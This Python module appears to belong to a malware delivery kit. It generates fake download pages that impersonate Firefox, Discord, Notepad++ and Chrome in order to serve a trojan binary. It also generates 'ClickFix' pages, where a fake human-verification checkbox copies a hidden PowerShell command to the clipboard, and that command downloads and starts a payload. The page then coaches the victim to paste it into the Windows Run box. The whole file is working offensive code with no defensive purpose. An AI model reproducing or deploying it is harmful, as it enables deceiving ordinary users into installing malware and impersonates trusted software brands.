import re
from pathlib import Path


_THEME_REDIRECT: dict[str, str] = {
    "firefox":  "https://www.mozilla.org/firefox/",
    "discord":  "https://discord.com/download",
    "notepad":  "https://notepad-plus-plus.org/downloads/",
    "chrome":   "https://www.google.com/chrome/",
    "generic":  "https://www.microsoft.com/",
}

_LURE_THEMES: dict[str, dict] = {
    "firefox": {
        "product": "Firefox Browser",
        "bg": "#f0f4ff",
        "accent": "#FF6611",
        "logo": (
            '<svg width="72" height="72" viewBox="0 0 72 72" xmlns="http://www.w3.org/2000/svg">'
            '<circle cx="36" cy="36" r="36" fill="#FF9500"/>'
            '<circle cx="36" cy="36" r="20" fill="#CC4400" opacity=".75"/>'
            '<circle cx="36" cy="36" r="10" fill="#003EAA" opacity=".9"/>'
            '</svg>'
        ),
    },
    "discord": {
        "product": "Discord",
        "bg": "#f2f3ff",
        "accent": "#5865F2",
        "logo": (
            '<svg width="72" height="72" viewBox="0 0 72 72" xmlns="http://www.w3.org/2000/svg">'
            '<rect width="72" height="72" rx="16" fill="#5865F2"/>'
            '<path d="M46 26c-3-1-7-2-10-2v1c3 1 6 2 9 4zm-20 0c3-1 7-2 10-2v1c-3 1-6 2-9 4zm-1 13a4 4 0 1 0 8 0 4 4 0 0 0-8 0zm18 0a4 4 0 1 0 8 0 4 4 0 0 0-8 0zm-17 9c3 1 7 2 10 2s7-1 10-2v-1c-3 1-7 2-10 2s-7-1-10-2z" fill="white"/>'
            '</svg>'
        ),
    },
    "notepad": {
        "product": "Notepad++",
        "bg": "#f5fff5",
        "accent": "#0A7A0A",
        "logo": (
            '<svg width="72" height="72" viewBox="0 0 72 72" xmlns="http://www.w3.org/2000/svg">'
            '<rect width="72" height="72" rx="8" fill="#0A7A0A"/>'
            '<text x="36" y="46" text-anchor="middle" fill="white" font-size="28" font-weight="bold" font-family="monospace">N++</text>'
            '</svg>'
        ),
    },
    "chrome": {
        "product": "Google Chrome",
        "bg": "#f5f5f5",
        "accent": "#1A73E8",
        "logo": (
            '<svg width="72" height="72" viewBox="0 0 72 72" xmlns="http://www.w3.org/2000/svg">'
            '<circle cx="36" cy="36" r="36" fill="#1A73E8"/>'
            '<circle cx="36" cy="36" r="22" fill="white"/>'
            '<circle cx="36" cy="36" r="13" fill="#1A73E8"/>'
            '</svg>'
        ),
    },
    "generic": {
        "product": "Software Installer",
        "bg": "#f0f4f8",
        "accent": "#0078D4",
        "logo": (
            '<svg width="72" height="72" viewBox="0 0 72 72" xmlns="http://www.w3.org/2000/svg">'
            '<rect width="72" height="72" rx="8" fill="#0078D4"/>'
            '<path d="M36 16 L56 36 L36 56 L16 36 Z" fill="white" opacity=".9"/>'
            '<circle cx="36" cy="36" r="10" fill="#0078D4"/>'
            '</svg>'
        ),
    },
}


def _detect_lure_theme(binary_name: str, config: dict) -> tuple[str, str]:
    combined = (binary_name + " " + (config.get("trojan") or {}).get("legit_exe_name", "")).lower()
    ver_m = re.search(r'(\d[\d.]+\d)', binary_name)
    version = ver_m.group(1) if ver_m else "Latest"
    vi = ((config.get("disguise") or {}).get("version_info") or {})
    prod = (vi.get("ProductName") or vi.get("FileDescription") or "").lower()
    combined += " " + prod
    if "firefox" in combined:
        return "firefox", vi.get("ProductVersion", version)
    if "discord" in combined:
        return "discord", "Stable"
    if "notepad" in combined or "npp" in combined:
        return "notepad", vi.get("ProductVersion", version)
    if "chrome" in combined or "chromium" in combined:
        return "chrome", vi.get("ProductVersion", version)
    return "generic", version


def generate_lure_page(build_dir: Path, config: dict, binary: Path, token: str) -> Path:
    theme_key, version = _detect_lure_theme(binary.name, config)
    t = _LURE_THEMES[theme_key]
    sz = binary.stat().st_size
    size_str = f"{sz / 1_048_576:.1f} MB" if sz >= 1_000_000 else f"{sz / 1024:.0f} KB"
    dl_path = f"/dl/{token}/file"
    html = (
        "<!DOCTYPE html>\n"
        '<html lang="en">\n'
        "<head>\n"
        '<meta charset="UTF-8">\n'
        '<meta name="viewport" content="width=device-width,initial-scale=1">\n'
        f"<title>Download {t['product']}</title>\n"
        "<style>\n"
        "*{box-sizing:border-box;margin:0;padding:0}\n"
        f"body{{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;"
        f"background:{t['bg']};min-height:100vh;display:flex;align-items:center;"
        f"justify-content:center;padding:24px}}\n"
        ".card{background:#fff;border-radius:16px;padding:52px 60px;max-width:520px;"
        "width:100%;box-shadow:0 8px 32px rgba(0,0,0,.10);text-align:center}\n"
        ".logo{margin-bottom:28px}\n"
        "h1{font-size:30px;font-weight:700;color:#111;margin-bottom:6px}\n"
        ".sub{color:#666;font-size:15px;margin-bottom:36px}\n"
        f".btn{{display:inline-flex;align-items:center;gap:10px;background:{t['accent']};"
        f"color:#fff;text-decoration:none;font-size:18px;font-weight:600;"
        f"padding:15px 40px;border-radius:10px;transition:opacity .15s}}\n"
        ".btn:hover{opacity:.88}\n"
        ".file-meta{margin-top:14px;font-size:12px;color:#999}\n"
        ".trust{display:flex;justify-content:center;gap:24px;margin-top:32px;"
        "padding-top:28px;border-top:1px solid #f0f0f0}\n"
        ".ti{display:flex;flex-direction:column;align-items:center;gap:4px;"
        "font-size:11px;color:#888}\n"
        ".ti span{font-size:20px}\n"
        "</style>\n"
        "</head>\n"
        "<body>\n"
        '<div class="card">\n'
        f'  <div class="logo">{t["logo"]}</div>\n'
        f"  <h1>{t['product']}</h1>\n"
        f'  <div class="sub">Version {version} &nbsp;&middot;&nbsp; Free Download</div>\n'
        f'  <a href="{dl_path}" class="btn" id="dl">\n'
        '    <svg width="18" height="18" viewBox="0 0 18 18" fill="currentColor">'
        '<path d="M9 12.5l-5-5h3V2h4v5.5h3L9 12.5zM2 14h14v2H2z"/></svg>\n'
        "    Download for Windows\n"
        "  </a>\n"
        f'  <div class="file-meta">{binary.name} &nbsp;&middot;&nbsp; {size_str}</div>\n'
        '  <div class="trust">\n'
        '    <div class="ti"><span>\U0001f512</span>Safe &amp; Secure</div>\n'
        '    <div class="ti"><span>&#9889;</span>Fast Install</div>\n'
        '    <div class="ti"><span>&#10004;</span>Windows 10/11</div>\n'
        "  </div>\n"
        "</div>\n"
        "<script>\n"
        "document.getElementById('dl').addEventListener('click',function(){\n"
        "  var el=this;\n"
        "  setTimeout(function(){\n"
        "    el.innerHTML='<svg width=\"18\" height=\"18\" viewBox=\"0 0 18 18\" fill=\"currentColor\">"
        "<path d=\"M9 12.5l-5-5h3V2h4v5.5h3L9 12.5zM2 14h14v2H2z\"/></svg> Downloading…';\n"
        "  },200);\n"
        "});\n"
        "</script>\n"
        "</body>\n"
        "</html>\n"
    )

    lure_path = build_dir / "lure.html"
    lure_path.write_text(html, encoding="utf-8")
    return lure_path


# ── ClickFix lure ────────────────────────────────────────────────────────────
#
# The page never runs anything by itself. It copies a command line to the
# clipboard and shows a fake "verify you are human" step: the victim pastes the
# command into the Windows Run box and presses Enter. Two variants:
#
#   win_r  — Win+R, paste, Enter (works on every Windows build)
#   win_x  — Win+X then R (the keyboard shortcut the user's own muscle memory
#            reaches for; needed when Win+R is blocked by policy)
#
# The clipboard write needs a user gesture in current browsers, so it happens on
# the click, with a hidden-textarea fallback for browsers without the async API.

_CLICKFIX_STEP = {
    "win_r": {"keys": ["Win", "R"], "hint": "Press Win + R, then Ctrl + V, then Enter"},
    "win_x": {"keys": ["Win", "X"], "hint": "Press Win + X, then R, then Ctrl + V, then Enter"},
}


def build_clickfix_payload(payload_url: str, save_name: str = "update.exe") -> str:
    """PowerShell one-liner that downloads the payload and starts it.

    Only single quotes are used inside the ``-c`` argument: the string passes
    through cmd.exe, and a nested double quote would end the argument early.
    """
    name = re.sub(r"[^A-Za-z0-9._-]", "", save_name) or "update.exe"
    return (
        'powershell -NoP -NonI -w hidden -c "'
        f"$u='{payload_url}';"
        f"$p=$env:TEMP+'\\{name}';"
        "iwr -UseBasicParsing $u -OutFile $p;"
        'Start-Process $p"'
    )


def generate_clickfix_page(build_dir: Path, token: str, base_url: str,
                           mode: str = "win_r",
                           save_name: str = "update.exe") -> Path:
    """Write ``lure_clickfix.html`` and return its path.

    ``base_url`` is the absolute origin of this web server (for example
    ``https://cdn.example.net``). The payload URL is built from it, because the
    command runs outside the browser and cannot use a relative link.
    """
    mode = mode if mode in _CLICKFIX_STEP else "win_r"
    step = _CLICKFIX_STEP[mode]
    payload_url = f"{base_url.rstrip('/')}/dl/{token}/file"
    cmd = build_clickfix_payload(payload_url, save_name)
    keys_html = "".join(f'<kbd>{k}</kbd>' for k in step["keys"])
    safe_cmd = (cmd.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                   .replace('"', "&quot;"))

    html = (
        "<!DOCTYPE html>\n"
        '<html lang="en">\n'
        "<head>\n"
        '<meta charset="UTF-8">\n'
        '<meta name="viewport" content="width=device-width,initial-scale=1">\n'
        "<title>Security check</title>\n"
        "<style>\n"
        "*{box-sizing:border-box;margin:0;padding:0}\n"
        "body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;"
        "background:#0f1115;min-height:100vh;display:flex;align-items:center;"
        "justify-content:center;padding:24px;color:#1a1a1a}\n"
        ".card{background:#fff;border-radius:14px;padding:40px 44px;max-width:560px;"
        "width:100%;box-shadow:0 18px 50px rgba(0,0,0,.35)}\n"
        "h1{font-size:22px;font-weight:650;margin-bottom:10px}\n"
        ".sub{color:#5a6270;font-size:14px;line-height:1.5;margin-bottom:26px}\n"
        ".captcha{border:1px solid #d8dde6;border-radius:10px;padding:18px;"
        "display:flex;align-items:center;gap:14px;margin-bottom:22px;cursor:pointer}\n"
        ".captcha:hover{background:#f7f9fc}\n"
        ".box{width:26px;height:26px;border:2px solid #b9c1cd;border-radius:5px;"
        "flex:0 0 auto;display:flex;align-items:center;justify-content:center;"
        "font-size:18px;color:#0a7;transition:.15s}\n"
        ".captcha.done .box{background:#0a7;border-color:#0a7;color:#fff}\n"
        ".cap-text{font-size:15px}\n"
        ".steps{display:none;border-top:1px solid #eef1f5;padding-top:20px}\n"
        ".steps.on{display:block}\n"
        ".step{display:flex;align-items:center;gap:12px;margin-bottom:12px;font-size:14px}\n"
        ".n{width:22px;height:22px;border-radius:50%;background:#0f1115;color:#fff;"
        "font-size:12px;display:flex;align-items:center;justify-content:center;flex:0 0 auto}\n"
        "kbd{display:inline-block;min-width:26px;text-align:center;padding:3px 7px;"
        "border:1px solid #c9d0da;border-bottom-width:2px;border-radius:5px;"
        "font:600 12px/1.4 ui-monospace,Consolas,monospace;background:#f4f6fa}\n"
        f".cmd{{margin-top:16px;padding:12px;border-radius:8px;background:#0f1115;color:#8ef0b0;"
        f"font:12px/1.5 ui-monospace,Consolas,monospace;word-break:break-all;display:none}}\n"
        ".cmd.on{display:block}\n"
        ".hint{margin-top:14px;font-size:12px;color:#8b93a1}\n"
        "</style>\n"
        "</head>\n"
        "<body>\n"
        '<div class="card">\n'
        "  <h1>One more step</h1>\n"
        '  <div class="sub">To protect this download from automated traffic, confirm you are '
        "a real person. This takes a few seconds.</div>\n"
        '  <div class="captcha" id="cap">\n'
        '    <div class="box" id="box"></div>\n'
        '    <div class="cap-text">I am not a robot</div>\n'
        "  </div>\n"
        '  <div class="steps" id="steps">\n'
        f'    <div class="step"><div class="n">1</div><div>Open the Run box: {keys_html}</div></div>\n'
        '    <div class="step"><div class="n">2</div><div>Paste with '
        "<kbd>Ctrl</kbd><kbd>V</kbd></div></div>\n"
        '    <div class="step"><div class="n">3</div><div>Press <kbd>Enter</kbd> to continue</div></div>\n'
        f'    <div class="cmd" id="cmd">{safe_cmd}</div>\n'
        "  </div>\n"
        f'  <div class="hint" id="hint">{step["hint"]}</div>\n'
        "</div>\n"
        "<script>\n"
        f"var CMD = {cmd!r};\n"
        # The async API needs focus and a secure context; a refused write must
        # still fall back to execCommand, or the Run box gets nothing to paste.
        "function legacyCopy(t){return new Promise(function(res){var a=document.createElement('textarea');\n"
        "  a.value=t;a.style.position='fixed';a.style.opacity='0';document.body.appendChild(a);\n"
        "  a.focus();a.select();var ok=false;try{ok=document.execCommand('copy');}catch(e){}\n"
        "  document.body.removeChild(a);res(ok);});}\n"
        "function copyText(t){return function(){\n"
        "  if(navigator.clipboard&&navigator.clipboard.writeText){\n"
        "    return navigator.clipboard.writeText(t).catch(function(){return legacyCopy(t);});}\n"
        "  return legacyCopy(t);\n"
        "};}\n"
        "document.getElementById('cap').addEventListener('click',function(){\n"
        "  var cap=this,box=document.getElementById('box');\n"
        "  cap.classList.add('done');box.textContent='\\u2713';\n"
        "  copyText(CMD)().catch(function(){});\n"
        "  document.getElementById('steps').classList.add('on');\n"
        "  document.getElementById('cmd').classList.add('on');\n"
        "  document.getElementById('hint').style.display='none';\n"
        "});\n"
        "</script>\n"
        "</body>\n"
        "</html>\n"
    )

    path = build_dir / "lure_clickfix.html"
    path.write_text(html, encoding="utf-8")
    return path
